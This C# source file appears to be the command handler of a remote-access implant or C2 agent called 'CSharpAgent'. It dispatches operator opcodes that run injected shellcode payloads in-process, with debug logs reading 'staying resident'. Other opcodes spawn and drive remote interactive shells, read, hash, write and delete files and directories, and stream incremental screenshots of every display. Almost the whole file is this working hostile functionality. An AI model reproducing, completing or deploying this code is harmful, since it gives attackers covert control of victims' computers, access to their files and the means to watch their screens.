using System;
using System.Text;

namespace CSharpAgent
{
    public static class Commands
    {
        internal static byte[] Dispatch(byte[] command)
        {
            var corrId = command.Length >= 5 ? BinaryReader.ReadU32(command, 1) : 0;
            if (command.Length == 0) return Reply(2, 0);
            if (command[0] == 10)
            {
#if DEBUG
                Logger.Error("[exit] cmd 0x0A - operator Exit, Environment.Exit(0) kills this process now");
#endif
                Environment.Exit(0);
                return null; // unreachable - Exit never returns
            }
            if (command[0] == 12)
            {
                try
                {
                    var binLen = command.Length >= 9 ? (int)BinaryReader.ReadU32(command, 5) : 0;
                    if (binLen <= 0 || binLen > command.Length - 9)
                    {
#if DEBUG
                        Logger.Error("[exit] 0x0C - bad or missing payload length, replying status 1 (nothing to inject)");
#endif
                        return Reply(1, corrId); // no/short payload => nothing to inject
                    }
                    var payload = new byte[binLen];
                    Array.Copy(command, 9, payload, 0, binLen);
                    var start = 9 + binLen;
                    while (start < command.Length)
                    {
                        var nl = Array.IndexOf(command, (byte)'\n', start);
                        var end = nl < 0 ? command.Length : nl;
                        var line = Encoding.ASCII.GetString(command, start, end - start).TrimEnd('\r');
                        var eq = line.IndexOf('=');
                        if (eq > 0)
                            Environment.SetEnvironmentVariable(line.Substring(0, eq), line.Substring(eq + 1),
                                EnvironmentVariableTarget.Process);
                        if (nl < 0) break;
                        start = nl + 1;
                    }

#if DEBUG
                    Logger.Info("[0x0C] inject - payload {0} bytes taken from the command, calling ShellcodeRunner.RunPayload", payload.Length);
#endif
                    ShellcodeRunner.RunPayload(payload);

#if DEBUG
                    Logger.Info("[0x0C] done - PIC agent injected into this process, staying resident, replying status 0");
#endif
                    return Reply(0, corrId);
                }
#if DEBUG
                catch (Exception ex)
                {
                    Logger.Error("[exit] 0x0C failed {0}", ex.Message);
                    return Reply(1, corrId);
                }
#else
                catch (Exception)
                {
                    return Reply(1, corrId);
                }
#endif
            }
            if (command[0] == 1 || command[0] == 2 || command[0] == 3 || command[0] == 4)
            {
                try
                {
                    byte[] body;
                    if (command[0] == 1)
                    {
                        body = ShellCommands.Open();
                    }
                    else
                    {
                        if (command.Length < 5 + 8)
                        {
#if DEBUG
                            Logger.Error("[shell] 0x0{0} - missing shell id, replying status 1", command[0]);
#endif
                            return Reply(1, corrId);
                        }
                        var shellId = BinaryReader.ReadU64(command, 5);
                        if (command[0] == 2)
                            body = ShellCommands.Write(shellId, command, 5 + 8, command.Length - 5 - 8);
                        else if (command[0] == 3)
                            body = ShellCommands.Read(shellId);
                        else
                            body = ShellCommands.Close(shellId);
                    }
                    return body == null ? Reply(1, corrId) : ReplyWithBody(0, corrId, body);
                }

#if DEBUG
                catch (Exception ex)
                {
                    Logger.Error("[exit] shell 0x0{0} threw {1}", command[0], ex.Message);
                    return Reply(1, corrId);
                }
#else
                catch (Exception)
                {
                    return Reply(1, corrId);
                }
#endif
            }
            if (command[0] == 5 || command[0] == 6 || command[0] == 7)
            {
                try
                {
                    byte[] body;
                    if (command[0] == 5)
                    {
                        byte[] listingBody;
                        return ReplyWithBody(ListDirectory(command, out listingBody), corrId, listingBody);
                    }
                    else
                    {
                        if (command.Length < 5 + 16 + 2)
                            return Reply(1, corrId);
                        var path = DecodePath(command, 5 + 16);
                        if (path == null)
                            body = null;
                        else if (command[0] == 6)
                            body = GetFileContent(path,
                                BinaryReader.ReadU64(command, 5 + 8),
                                BinaryReader.ReadU64(command, 5));
                        else
                            body = GetFileChunkHash(path,
                                BinaryReader.ReadU64(command, 5 + 8),
                                BinaryReader.ReadU64(command, 5));
                    }
#if DEBUG
                    if (body == null)
                        Logger.Error("[fs] 0x0{0} filesystem operation failed - replying status 1 (path/open/read/encode failure; see Fs.cs)", command[0]);
#endif
                    return body == null ? Reply(1, corrId) : ReplyWithBody(0, corrId, body);
                }

#if DEBUG
                catch (Exception ex)
                {
                    Logger.Error("[exit] fs 0x0{0} threw {1}", command[0], ex.Message);
                    return Reply(1, corrId);
                }
#else
                catch (Exception)
                {
                    return Reply(1, corrId);
                }
#endif
            }
            if (command[0] == 8 || command[0] == 9)
            {
                try
                {
                    byte[] body;
                    if (command[0] == 8)
                        body = ScreenCommands.GetDisplays();
                    else
                        body = ScreenCommands.GetScreenshot(command);
#if DEBUG
                    if (body == null)
                        Logger.Error("[screen] 0x0{0} screen operation failed - replying status 1 (enumerate/capture/encode failure)", command[0]);
#endif
                    return body == null ? Reply(1, corrId) : ReplyWithBody(0, corrId, body);
                }

#if DEBUG
                catch (Exception ex)
                {
                    Logger.Error("[exit] screen 0x0{0} threw {1}", command[0], ex.Message);
                    return Reply(1, corrId);
                }
#else
                catch (Exception)
                {
                    return Reply(1, corrId);
                }
#endif
            }
            if (command[0] == 13 || command[0] == 14 || command[0] == 15 || command[0] == 16)
            {
                byte[] body;
                try
                {
                    uint status;
                    if (command[0] == 13)
                        status = WriteFile(command, out body);
                    else if (command[0] == 14)
                        status = CreateDirectory(command, out body);
                    else if (command[0] == 15)
                        status = DeleteDirectory(command, out body);
                    else
                        status = DeleteFile(command, out body);
                    return ReplyWithBody(status, corrId, body);
                }
#if DEBUG
                catch (Exception ex)
                {
                    Logger.Error("[exit] fs {0} threw {1}", OpName(command[0]), ex.Message);
                }
#else
                catch (Exception)
                {
                }
#endif
                // the failure site's own cause: the parser or the platform said nothing more
                return ReplyWithBody(1, corrId, CauseBody(SiteOf(command[0])));
            }
            return Reply(2, corrId);
        }

        private static string OpName(byte op)
        {
            return op == 13 ? "0x0D WriteFile" : op == 14 ? "0x0E CreateDirectory" : op == 15 ? "0x0F DeleteDirectory" : "0x10 DeleteFile";
        }

        private static uint SiteOf(byte op)
        {
            return op == 13 ? FsErrorCode.WriteFailed : op == 14 ? FsErrorCode.CreateDirFailed
                : op == 15 ? FsErrorCode.DeleteDirFailed : FsErrorCode.DeleteFailed;
        }

        private static byte[] CauseBody(uint cause)
        {
            var body = new byte[4];
            BinaryWriter.WriteU32(body, 0, cause);
            return body;
        }

        private static byte[] Reply(uint status, uint corrId)
        {
            var frame = new byte[8];
            BinaryWriter.WriteU32(frame, 0, status);
            BinaryWriter.WriteU32(frame, 4, corrId);
            return frame;
        }

        private static byte[] ReplyWithBody(uint status, uint corrId, byte[] body)
        {
            var frame = new byte[8 + body.Length];
            BinaryWriter.WriteU32(frame, 0, status);
            BinaryWriter.WriteU32(frame, 4, corrId);
            Buffer.BlockCopy(body, 0, frame, 8, body.Length);
            return frame;
        }

        // file system commands
        private const ulong MaxFileChunkSize = 16UL * 1024 * 1024;
        private const ulong MaxWriteChunkSize = 16UL * 1024 * 1024;   // one 0x0D chunk, refused above this, never clamped
        private const ulong HashPassCeiling = 0xffff;
        private const int MaxPathUnits = 2048;
        private const byte OpenWrite = File.ModeWrite;       // the open flags 0x0D's mode byte carries
        private const byte OpenAppend = File.ModeAppend;
        private const byte OpenCreate = File.ModeCreate;
        private const byte OpenTruncate = File.ModeTruncate;

        private static uint ListDirectory(byte[] command, out byte[] body)
        {
            ListingRequest request;
            if (!PagedListing.ParseRequest(command, 5, command.Length - 5, out request))
                return Refuse(FsErrorCode.MalformedCommand, out body);

            if (request.Block == ListingBlock.Close)
            {
                ListingCursors.Default.Close(request.Cursor);
                body = new byte[0];
                return 0;
            }

            string path = DecodePath(command, 5);
            if (path == null)
                return Refuse(FsErrorCode.PathTooLong, out body);

            ListingCursors cursors = ListingCursors.Default;
            ListingCursors.Listing listing;
            if (request.Block == ListingBlock.Open)
            {
                listing = cursors.Open(path, PagedListing.ClampMaxEntries(request.MaxEntries));
                if (listing == null)
                    return Refuse(FsErrorCode.CauseOf(cursors.LastOpenStatus, FsErrorCode.OpenFailed), out body);
            }
            else
            {
                listing = cursors.Find(request.Cursor);
                if (listing == null)
                    return Refuse(FsErrorCode.MalformedCommand, out body);
            }

            ListingPage page;
            uint errorStatus;
            byte[] frame = PagedListing.WritePage(listing, new ListingLimits(listing.MaxEntries), out page, out errorStatus);
            if (frame == null)
            {
                cursors.Close(listing.Cursor);
                return Refuse(FsErrorCode.CauseOf(errorStatus, FsErrorCode.ReadFailed), out body);
            }
            if (!page.HasMore)
                cursors.Close(listing.Cursor);

            if (!page.HasMore && request.Block == ListingBlock.Open)
                frame = PagedListing.CompactToWholeListing(frame);
            body = frame;
            return 0;
        }

        private static uint Refuse(uint cause, out byte[] body)
        {
            return Refuse(cause, "0x05 ListDirectory", out body);
        }

        private static uint Refuse(uint cause, string what, out byte[] body)
        {
#if DEBUG
            Logger.Error("[fs] {0} refused - replying status 1 with cause {1}", what, cause);
#endif
            body = CauseBody(cause);
            return 1;
        }

        // Get file content
        private static byte[] GetFileContent(string path, ulong offset, ulong count)
        {
            if (count > MaxFileChunkSize)
                count = MaxFileChunkSize;

            var file = File.Open(path, File.ModeRead);
            if (file == null)
            {
                return null;
            }
            try
            {
                if (!file.SetOffset(offset))
                    return null;

                var data = new byte[(int)count];
                ulong bytesRead = 0;
                if (count > 0)
                {
                    int read = file.Read(data);
                    if (read < 0)
                    {
                        return null;
                    }
                    bytesRead = (ulong)read;
                }
                var body = new byte[8 + (int)bytesRead];
                BinaryWriter.WriteU64(body, 0, bytesRead);
                Buffer.BlockCopy(data, 0, body, 8, (int)bytesRead);
                return body;
            }
            finally { file.Close(); }
        }

        // Get file chunk hash
        private static byte[] GetFileChunkHash(string path, ulong offset, ulong chunkSize)
        {
            if (chunkSize == 0)
                chunkSize = ulong.MaxValue;

            var file = File.Open(path, File.ModeRead);
            if (file == null)
                return null;

            try
            {
                var passSize = chunkSize < HashPassCeiling ? chunkSize : HashPassCeiling;
                var buffer = new byte[(int)passSize];
                ulong totalRead = 0;

                var sha = new SHA256();
                while (totalRead < chunkSize)
                {
                    var remaining = chunkSize - totalRead;
                    var toRead = remaining < passSize ? remaining : passSize;
                    if (!file.SetOffset(offset + totalRead))
                        return null;
                    int read = file.Read(buffer);
                    if (read < 0)
                        return null;
                    if (read == 0)
                        break;
                    if (read > (int)toRead)
                        read = (int)toRead;
                    sha.Update(buffer, 0, read);
                    totalRead += (ulong)read;
                }

                var digest = new byte[SHA256Traits.DigestSize];
                sha.Final(digest, 0);
                return digest;
            }
            finally { file.Close(); }
        }

        // WriteFile (0x0D): [size u64][offset u64][mode u8][path][size bytes]. One chunk of an
        // upload: the file is opened per chunk (create/truncate as the mode says), put at the
        // absolute offset unless appending, and the count written is the reply. A chunk of no
        // data is how an empty file is made.
        private static uint WriteFile(byte[] command, out byte[] body)
        {
            if (command.Length < 5 + 17)
                return Refuse(FsErrorCode.MalformedCommand, "0x0D WriteFile", out body);

            var size = BinaryReader.ReadU64(command, 5);
            var offset = BinaryReader.ReadU64(command, 13);
            var mode = (byte)(command[21] & (OpenWrite | OpenAppend | OpenCreate | OpenTruncate));
            var truncating = (mode & OpenTruncate) != 0;
            if ((mode & (OpenWrite | OpenAppend)) == 0
                || (truncating && ((mode & OpenWrite) == 0 || (mode & OpenAppend) != 0 || offset != 0))
                || size > MaxWriteChunkSize)
                return Refuse(FsErrorCode.MalformedCommand, "0x0D WriteFile", out body);

            int next;
            bool tooLong;
            string path = DecodePathAt(command, 22, out next, out tooLong);
            if (tooLong)
                return Refuse(FsErrorCode.PathTooLong, "0x0D WriteFile", out body);
            if (path == null || path.Length == 0 || (ulong)(command.Length - next) != size)
                return Refuse(FsErrorCode.MalformedCommand, "0x0D WriteFile", out body);

            var file = File.Open(path, mode);
            if (file == null)
                return Refuse(FsErrorCode.CauseOf(File.LastOpenStatus, FsErrorCode.OpenFailed), "0x0D WriteFile", out body);
            try
            {
                if (offset > 0 && (mode & OpenAppend) == 0)
                {
                    uint status;
                    if (!file.SetOffset(offset, out status))
                        return Refuse(FsErrorCode.CauseOf(status, FsErrorCode.SeekFailed), "0x0D WriteFile", out body);
                }

                ulong written = 0;
                if (size > 0)
                {
                    uint status;
                    var count = file.Write(command, next, (int)size, out status);
                    if (count < 0)
                        return Refuse(FsErrorCode.CauseOf(status, FsErrorCode.WriteFailed), "0x0D WriteFile", out body);
                    written = (ulong)count;
                }

                body = new byte[8];
                BinaryWriter.WriteU64(body, 0, written);
                return 0;
            }
            finally { file.Close(); }
        }

        // CreateDirectory (0x0E): [path]. The one directory named; a missing parent is not made.
        private static uint CreateDirectory(byte[] command, out byte[] body)
        {
            int next;
            bool tooLong;
            string path = DecodePathAt(command, 5, out next, out tooLong);
            if (tooLong)
                return Refuse(FsErrorCode.PathTooLong, "0x0E CreateDirectory", out body);
            if (path == null || path.Length == 0 || next != command.Length)
                return Refuse(FsErrorCode.MalformedCommand, "0x0E CreateDirectory", out body);

            uint status;
            if (!Directory.Create(path, out status))
                return Refuse(FsErrorCode.CauseOf(status, FsErrorCode.CreateDirFailed), "0x0E CreateDirectory", out body);
            body = new byte[0];
            return 0;
        }

        // DeleteDirectory (0x0F): [path][flags u8]; bit 0 of flags takes the whole tree. The reply
        // counts the entries taken and the ones left behind; a refusal carries its cause first.
        private static uint DeleteDirectory(byte[] command, out byte[] body)
        {
            int next;
            bool tooLong;
            string path = DecodePathAt(command, 5, out next, out tooLong);
            if (tooLong)
                return Refuse(FsErrorCode.PathTooLong, "0x0F DeleteDirectory", out body);
            if (path == null || path.Length == 0 || next < 0 || next + 1 != command.Length)
                return Refuse(FsErrorCode.MalformedCommand, "0x0F DeleteDirectory", out body);

            uint deleted, failed;
            var cause = TreeDelete.Remove(path, (command[next] & TreeDelete.Recursive) != 0, out deleted, out failed);
            body = new byte[cause == 0 ? 8 : 12];
            if (cause != 0)
                BinaryWriter.WriteU32(body, 0, cause);
            BinaryWriter.WriteU32(body, cause == 0 ? 0 : 4, deleted);
            BinaryWriter.WriteU32(body, cause == 0 ? 4 : 8, failed);
            return cause == 0 ? 0u : 1u;
        }

        // DeleteFile (0x10): [path]. A link goes as the link; a directory is refused unread.
        private static uint DeleteFile(byte[] command, out byte[] body)
        {
            int next;
            bool tooLong;
            string path = DecodePathAt(command, 5, out next, out tooLong);
            if (tooLong)
                return Refuse(FsErrorCode.PathTooLong, "0x10 DeleteFile", out body);
            if (path == null || path.Length == 0 || next != command.Length)
                return Refuse(FsErrorCode.MalformedCommand, "0x10 DeleteFile", out body);

            uint status;
            if (File.Delete(path, out status))
            {
                body = new byte[0];
                return 0;
            }
            // a link to a directory is opened as the reparse point but refused as a file:
            // it is taken in the directory's shape, still as the link
            if (FsErrorCode.CauseOf(status, FsErrorCode.DeleteFailed) == FsErrorCode.IsDirectory && Directory.IsLink(path)
                && Directory.Delete(path, out status))
            {
                body = new byte[0];
                return 0;
            }
            return Refuse(FsErrorCode.CauseOf(status, FsErrorCode.DeleteFailed), "0x10 DeleteFile", out body);
        }

        // The UTF-16LE path at offset, '/' taken as '\', stopped at its wide NUL; next is where
        // that terminator ends. Null with tooLong set when the path runs past MaxPathUnits, null
        // without it when the terminator never comes.
        private static string DecodePathAt(byte[] command, int offset, out int next, out bool tooLong)
        {
            next = -1;
            tooLong = false;
            char[] path = new char[MaxPathUnits];
            int length = 0;

            for (var i = offset; i + 1 < command.Length; i += 2)
            {
                if (length >= MaxPathUnits)
                {
                    tooLong = true;
                    return null;
                }
                var c = (char)(command[i] | (command[i + 1] << 8));
                if (c == '\0')
                {
                    next = i + 2;
                    return new string(path, 0, length);
                }
                path[length++] = c == '/' ? '\\' : c;
            }
            return null;
        }

        private static string DecodePath(byte[] command, int offset)
        {
            char[] path = new char[MaxPathUnits];
            int length = 0;

            for (var i = offset; i + 1 < command.Length; i += 2)
            {
                var c = (char)(command[i] | (command[i + 1] << 8));
                if (c == '\0') break;
                path[length++] = c == '/' ? '\\' : c;
                if (length >= MaxPathUnits) return null;
            }
            return new string(path, 0, length);
        }
    }


    internal sealed class JpegBuffer
    {
        private byte[] _data;
        private uint _offset;
        internal bool AllocationFailed;

        internal uint Offset
        {
            get { return _offset; }
        }

        internal byte[] Data
        {
            get { return _data; }
        }

        internal void Reset()
        {
            _offset = 0;
            AllocationFailed = false;
        }

        internal void ReserveForImage(uint width, uint height)
        {
            EnsureCapacity((uint)((width * height * 3) / 8 + 4096));
        }

        private void EnsureCapacity(uint needed)
        {
            if ((_data != null && (uint)_data.Length >= needed) || AllocationFailed)
                return;
            var grown = new byte[needed];
            if (_data != null)
                Array.Copy(_data, grown, _offset);
            _data = grown;
        }

        internal void Append(byte[] chunk, int offset, int count)
        {
            if (AllocationFailed)
                return;
            if ((long)_offset + count > (_data == null ? 0 : _data.Length))
            {
                var newSize = Math.Max((long)(_data == null ? 0 : _data.Length) * 2, (long)_offset + count);
                if (newSize > 0xFFFFFFFF)
                    newSize = 0xFFFFFFFF;
                if (newSize <= (_data == null ? 0 : _data.Length))
                {
                    AllocationFailed = true; // already at the 4 GB ceiling
                    return;
                }
                EnsureCapacity((uint)newSize);
                if (AllocationFailed)
                    return;
            }
            Array.Copy(chunk, offset, _data, _offset, count);
            _offset += (uint)count;
        }
    }

    internal sealed class ScreenGraphics
    {
        internal byte[] CurrentScreenshot; // the frame just captured (w*h*3)
        internal byte[] Screenshot;        // the diff base the receiver is believed to hold
        internal readonly JpegBuffer JpegBuffer = new JpegBuffer();
        internal byte[] Packet;            // persistent incremental-reply body (count + rects)
        internal int PacketSize;
        internal WinCaptureState CaptureState;
        internal int DeviceLeft;  // identity of the display the capture state was built for
        internal int DeviceTop;
        internal bool DeviceKnown;
        internal bool LastFrameClean; // previous frame had no dirty rects; enables the change gate
        internal bool BaseInvalid;    // diff base was reallocated; next reply must be a full frame
        internal uint StoredWidth;
        internal uint StoredHeight;

        // Drop the persistent capture state; the next capture re-creates it
        internal void ReleaseCaptureState()
        {
            if (CaptureState != null)
            {
                Screen.DestroyCaptureState(CaptureState);
                CaptureState = null;
            }
        }

        internal void SwapFrames()
        {
            var previous = CurrentScreenshot;
            CurrentScreenshot = Screenshot;
            Screenshot = previous;
        }

        internal bool IsInitialized()
        {
            return CurrentScreenshot != null && Screenshot != null;
        }

        internal void Init(ref ScreenDevice device)
        {
            if (device.Width == 0 || device.Height == 0 ||
                device.Width > 32768 || device.Height > 32768)
                return;
            var pixelBytes = (long)device.Width * device.Height * 3;
            if (CurrentScreenshot == null || StoredWidth != device.Width || StoredHeight != device.Height)
            {
                CurrentScreenshot = new byte[pixelBytes];
                Screenshot = new byte[pixelBytes];
                StoredWidth = device.Width;
                StoredHeight = device.Height;
                BaseInvalid = true;
            }
        }

        internal void PacketEnsure(long capacity)
        {
            if (Packet != null && Packet.LongLength >= capacity)
                return;
            var grown = new byte[capacity];
            if (Packet != null)
                Array.Copy(Packet, grown, PacketSize);
            Packet = grown;
        }

        internal bool PacketAppend(byte[] chunk, int offset, int count)
        {
            PacketEnsure((long)PacketSize + count);
            Array.Copy(chunk, offset, Packet, PacketSize, count);
            PacketSize += count;
            return true;
        }

        internal void PacketReset(int size)
        {
            PacketEnsure(size);
            PacketSize = size;
        }
    }

    internal static class ShellCommands
    {
        private const int ReadBufferSize = 4096;

        internal static byte[] Open()
        {
            ulong shellId;
            if (!ShellManager.Default.Open(out shellId))
            {
#if DEBUG
                Logger.Error("[shell] 0x01 OpenShell - spawn failed or no free slot of {0}", ShellManager.MaxStreams);
#endif
                return null;
            }
#if DEBUG
            Logger.Info("[shell] 0x01 OpenShell - shell opened, assigned id {0}", shellId);
#endif
            var body = new byte[8];
            BinaryWriter.WriteU64(body, 0, shellId);
            return body;
        }

        internal static byte[] Write(ulong shellId, byte[] command, int offset, int count)
        {
            var shell = ShellManager.Default.Get(shellId);
            if (shell == null)
            {
#if DEBUG
                Logger.Error("[shell] 0x02 WriteShell - no open shell for id {0}", shellId);
#endif
                return null;
            }

            while (count > 0 && command[offset + count - 1] == 0)
                count--;

            var written = shell.Write(command, offset, count);
            if (written < 0)
            {
#if DEBUG
                Logger.Error("[shell] 0x02 WriteShell - write to shell {0} failed", shellId);
#endif
                return null;
            }
#if DEBUG
            Logger.Info("[shell] 0x02 WriteShell - {0} bytes written to shell {1}", written, shellId);
#endif
            return new byte[0];
        }

        internal static byte[] Read(ulong shellId)
        {
            var shell = ShellManager.Default.Get(shellId);
            if (shell == null)
            {
#if DEBUG
                Logger.Error("[shell] 0x03 ReadShell - no open shell for id {0}", shellId);
#endif
                return null;
            }

            var buffer = new byte[ReadBufferSize];
            var read = shell.Read(buffer, ReadBufferSize);
            if (read < 0)
            {
#if DEBUG
                Logger.Error("[shell] 0x03 ReadShell - read from shell {0} failed", shellId);
#endif
                return null;
            }

            var body = new byte[read + 1];
            Array.Copy(buffer, 0, body, 0, read);
            return body;
        }

        internal static byte[] Close(ulong shellId)
        {
            ShellManager.Default.Close(shellId);
#if DEBUG
            Logger.Info("[shell] 0x04 CloseShell - shell closed for id {0}", shellId);
#endif
            return new byte[0];
        }
    }

    internal static class ScreenCommands
    {
        private const uint CaptureDepthQualityThreshold = 60;
        private const uint TileSize = 64;
        private const uint DiffThreshold = 24;

        private static ScreenDevice[] _devices;
        private static ScreenGraphics[] _graphics;

        private static byte[] IdleBody()
        {
            var body = new byte[4];
            BinaryWriter.WriteU32(body, 0, 0);
            return body;
        }

        internal static byte[] GetDisplays()
        {
            var devices = Screen.GetDevices();
            if (devices == null)
            {
#if DEBUG
                Logger.Error("[screen] 0x08 - display enumeration failed");
#endif
                return null;
            }
            _devices = devices;

            var body = new byte[4 + devices.Length * 20];
            BinaryWriter.WriteU32(body, 0, (uint)devices.Length);
            var offset = 4;
            for (var i = 0; i < devices.Length; i++)
            {
                BinaryWriter.WriteU32(body, offset, (uint)devices[i].Left);
                BinaryWriter.WriteU32(body, offset + 4, (uint)devices[i].Top);
                BinaryWriter.WriteU32(body, offset + 8, devices[i].Width);
                BinaryWriter.WriteU32(body, offset + 12, devices[i].Height);
                BinaryWriter.WriteU32(body, offset + 16, (uint)devices[i].Primary);
                offset += 20;
            }
#if DEBUG
            Logger.Info("[screen] 0x08 GetDisplays: {0} display(s)", devices.Length);
#endif
            return body;
        }

        internal static byte[] GetScreenshot(byte[] command)
        {
            if (command.Length < 5 + 3 * 4)
                return null;
            var displayIndex = BinaryReader.ReadU32(command, 5);
            uint quality = BinaryReader.ReadU32(command, 9);
            var isFullScreen = BinaryReader.ReadU32(command, 13);
#if DEBUG
            Logger.Debug("[screen] 0x09 GetScreenshot display {0} quality {1} full {2}",
                displayIndex, quality, isFullScreen);
#endif

            if (_devices == null || _devices.Length == 0)
            {
                _devices = Screen.GetDevices();
                if (_devices == null)
                {
#if DEBUG
                    Logger.Error("[screen] 0x09 - display enumeration failed");
#endif
                    return null;
                }
            }

            if (displayIndex >= (uint)_devices.Length)
            {
#if DEBUG
                Logger.Error("[screen] 0x09 - display index {0} out of range ({1} displays)",
                    displayIndex, _devices.Length);
#endif
                return null;
            }

            var device = _devices[displayIndex];

            if (_graphics == null || _graphics.Length != _devices.Length)
                _graphics = new ScreenGraphics[_devices.Length];

            var graphics = _graphics[displayIndex];
            if (graphics == null)
            {
                graphics = new ScreenGraphics();
                _graphics[displayIndex] = graphics;
            }

            graphics.Init(ref device);

            if (!graphics.IsInitialized())
            {
#if DEBUG
                Logger.Error("[screen] 0x09 - screenshot buffers unavailable for display {0}", displayIndex);
#endif
                return null;
            }

            if (graphics.CaptureState == null || !graphics.DeviceKnown ||
                graphics.DeviceLeft != device.Left || graphics.DeviceTop != device.Top)
            {
                if (graphics.DeviceKnown &&
                    (graphics.DeviceLeft != device.Left || graphics.DeviceTop != device.Top))
                {
                    graphics.BaseInvalid = true;
                    graphics.LastFrameClean = false;
                }
                graphics.ReleaseCaptureState();
                graphics.CaptureState = Screen.CreateCaptureState(device);
                graphics.DeviceLeft = device.Left;
                graphics.DeviceTop = device.Top;
                graphics.DeviceKnown = true;
            }

            var forceFullFrame = isFullScreen != 0 || graphics.BaseInvalid;

            var captureOptions = new CaptureOptions();
            captureOptions.BitsPerPixel = (uint)(quality < CaptureDepthQualityThreshold ? 16 : 32);
            captureOptions.AllowSkip = !forceFullFrame && graphics.LastFrameClean;
            var captureStatus = new CaptureStatus();

            if (!Screen.Capture(device, graphics.CurrentScreenshot, graphics.CaptureState,
                    captureOptions, captureStatus))
            {
#if DEBUG
                Logger.Error("[screen] 0x09 - capture failed for display {0}", displayIndex);
#endif
                graphics.LastFrameClean = false;
                return null;
            }

            if (captureStatus.FrameUnchanged)
            {
                graphics.LastFrameClean = true;
                return IdleBody();
            }

            if (forceFullFrame || captureStatus.DepthChanged)
            {
                graphics.JpegBuffer.Reset();
                graphics.JpegBuffer.ReserveForImage(device.Width, device.Height);
                var jpeg = graphics.JpegBuffer;
                var encoded = JpegEncoder.Encode(delegate(byte[] chunk, int offset, int count)
                    {
                        jpeg.Append(chunk, offset, count);
                    },
                    (int)quality, (int)device.Width, (int)device.Height, 3,
                    graphics.CurrentScreenshot, 0, (int)device.Width);
                if (!encoded || graphics.JpegBuffer.AllocationFailed)
                {
#if DEBUG
                    Logger.Error("[screen] 0x09 - full-frame encode failed for display {0}", displayIndex);
#endif
                    return null;
                }

                graphics.LastFrameClean = false;
                graphics.SwapFrames();
                graphics.BaseInvalid = false; // full frame shipped - base now matches the receiver

                var jpegLength = (int)graphics.JpegBuffer.Offset;
                var body = new byte[4 + 12 + jpegLength];
                BinaryWriter.WriteU32(body, 0, 1); // one segment
                BinaryWriter.WriteU32(body, 4, 0); // x = 0
                BinaryWriter.WriteU32(body, 8, 0); // y = 0
                BinaryWriter.WriteU32(body, 12, (uint)jpegLength);
                Array.Copy(graphics.JpegBuffer.Data, 0, body, 16, jpegLength);
                return body;
            }

            var dirtyRects = ImageProcessor.FindDirtyRects(graphics.CurrentScreenshot, graphics.Screenshot,
                device.Width, device.Height, TileSize, DiffThreshold);

            if (dirtyRects.Length == 0)
            {
                graphics.LastFrameClean = true;
                return IdleBody();
            }

            graphics.LastFrameClean = false;
            var packetCapacity = 4L;

            for (var i = 0; i < dirtyRects.Length; i++)
            {
                var dr = dirtyRects[i];
                packetCapacity += (long)dr.Width * dr.Height * 3 / 8 + 4096 + 12;
            }
            graphics.PacketReset(4);

            for (var i = 0; i < dirtyRects.Length; i++)
            {
                var dr = dirtyRects[i];
                var rectWidth = (int)dr.Width;
                var rectHeight = (int)dr.Height;

                var headerOffset = graphics.PacketSize;
                var rectHeader = new byte[12];
                BinaryWriter.WriteU32(rectHeader, 0, dr.X);
                BinaryWriter.WriteU32(rectHeader, 4, dr.Y);
                BinaryWriter.WriteU32(rectHeader, 8, 0);
                graphics.PacketAppend(rectHeader, 0, rectHeader.Length);

                var packet = graphics;
                var encodeFailed = false;
                var encoded = JpegEncoder.Encode(delegate(byte[] chunk, int offset, int count)
                    {
                        if (!packet.PacketAppend(chunk, offset, count))
                            encodeFailed = true;
                    },
                    (int)quality, rectWidth, rectHeight, 3,
                    graphics.CurrentScreenshot, (int)((dr.Y * device.Width + dr.X) * 3),
                    (int)device.Width);
                if (!encoded || encodeFailed)
                {
#if DEBUG
                    Logger.Error("[screen] 0x09 - rect encode failed for display {0}", displayIndex);
#endif
                    return null;
                }

                var jpegLength2 = (uint)(graphics.PacketSize - headerOffset - rectHeader.Length);
                BinaryWriter.WriteU32(graphics.Packet, headerOffset + 8, jpegLength2);
            }

            graphics.SwapFrames();

            var finished = new byte[graphics.PacketSize];
            Array.Copy(graphics.Packet, 0, finished, 0, graphics.PacketSize);
            BinaryWriter.WriteU32(finished, 0, (uint)dirtyRects.Length);
            return finished;
        }
    }
}
